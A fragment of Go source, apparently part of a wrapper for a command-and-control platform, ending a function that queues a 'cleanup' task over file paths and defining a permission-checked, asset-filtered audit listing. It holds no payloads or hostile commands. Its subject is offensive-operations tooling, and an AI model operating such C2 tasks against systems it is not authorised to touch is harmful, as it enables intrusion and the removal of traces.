				return tool.createTask(arguments, "cleanup", map[string]any{"paths": paths}, c2DefaultWaitSeconds)

			} else {
				return types.C2Task{}, err_cap
			}

		} else {
			return types.C2Task{}, err1
		}

	} else {
		return types.C2Task{}, err0
	}

}

func (tool *C2) ListAudit() ([]types.C2AuditEvent, error) {

	if tool.hasAnyOperate() == false {
		return nil, fmt.Errorf("c2.C2: Missing c2.Operate permission.")
	} else {

		client, err0 := tool.ensureClient()

		if err0 == nil {

			entries, err1 := client.ListAudit()

			if err1 == nil {

				result := make([]types.C2AuditEvent, 0, len(entries))

				for _, entry := range entries {

					if entry.AssetID == "" || (tool.Capabilities != nil && tool.Capabilities.HasC2Operate(entry.AssetID) == true) {
						result = append(result, entry)
					}

				}

				return result, nil

			} else {
				return nil, err1
			}

		} else {
			return nil, err0
		}

	}
}
